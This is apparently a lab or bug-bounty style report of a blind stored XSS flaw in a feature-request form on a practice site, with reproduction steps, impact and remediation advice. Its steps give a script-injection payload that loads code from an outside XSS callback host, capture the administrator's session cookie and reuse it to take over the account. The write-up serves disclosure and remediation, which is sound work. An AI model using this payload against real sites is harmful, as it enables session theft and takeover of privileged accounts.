## Blind XSS - FeatureBoard Feature Requests

## Description
**Affected URL:** `https://featureboard.pwnedbox.site/`

A blind stored Cross-Site Scripting (XSS) vulnerability exists in the "Submit a Feature" feature of the application. User input submitted through the feature request fields is stored server-side without sanitization and rendered back unencoded when an administrator views the submitted feature request in the admin panel. Because the attacker cannot directly observe the execution (it only fires in a privileged user's browser), an out-of-band XSS callback service was used to confirm execution, and the captured session cookie demonstrates full account takeover.

This is a security issue because the injected script is persisted in the feature request data and executes in the administrator's browser context, with the administrator's session privileges, when the request is viewed, without the attacker needing visibility into the admin panel.

## Steps to Reproduce
1. Open `https://featureboard.pwnedbox.site/` and navigate to the "Submit a Feature" option.
2. Enter the payload `'"><script src=https://xss.report/c/navi></script>` into all available fields of the feature submission form and submit.
3. Log in to the lab's admin interface.
4. Open the submitted feature request and inspect the page source code.
5. Observe that the stored payload executes in the administrator's browser, loading the external script from the XSS callback domain.
6. Check the XSS callback dashboard (xss.report) and confirm that a callback was captured, including the administrator's session cookie.
7. Use the captured session cookie to authenticate as the administrator, confirming full account takeover.

## POC

Step 1: Submit the feature request form with payload `'"><script src=https://xss.report/c/navi></script>` in all available fields.

<img width="951" height="506" alt="image" src="https://github.com/user-attachments/assets/81784e96-c00d-4cd4-a96b-e39f56e8a227" />

Step 2: Log in to the admin panel, open the submitted feature request, and inspect the source code.

<img width="958" height="494" alt="image" src="https://github.com/user-attachments/assets/65f6f6bf-20b3-4ed6-a256-94db2f58882a" />
<img width="713" height="356" alt="image" src="https://github.com/user-attachments/assets/0b7c11f3-c29f-41d6-9ab0-92df5c1607dc" />

Step 3: Check the XSS callback dashboard for the captured request and session cookie.

<img width="707" height="523" alt="image" src="https://github.com/user-attachments/assets/bbc4a26e-fe2a-468d-a2e5-1e5ea8d7331e" />

Use the captured cookie to access the admin account.

**Result:** The unsanitized payload is stored server-side and executes when viewed by the administrator, loading the external script, capturing the admin's session cookie, and allowing full admin account takeover using that cookie, confirming blind stored XSS.

## Impact
1. Attacker-controlled script executes in the administrator's browser session.
2. Admin session cookie is captured, enabling full account takeover.
3. Attacker gains complete control of the administrator's account and privileges.
4. Attacker gains visibility into privileged admin panel content/actions via the callback.
5. The attacker can pivot to further attacks using the compromised admin session.

## Remediation
1. Apply output encoding to all feature request fields wherever they are rendered, especially in the admin panel.
2. Sanitize and validate input server-side before storing it, rejecting HTML/script content.
3. Set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies to prevent cookie theft via XSS.
4. Enforce a strict CSP to block loading of external scripts and inline script execution.
5. Treat all user-submitted content as untrusted, including in internal/admin-only views.
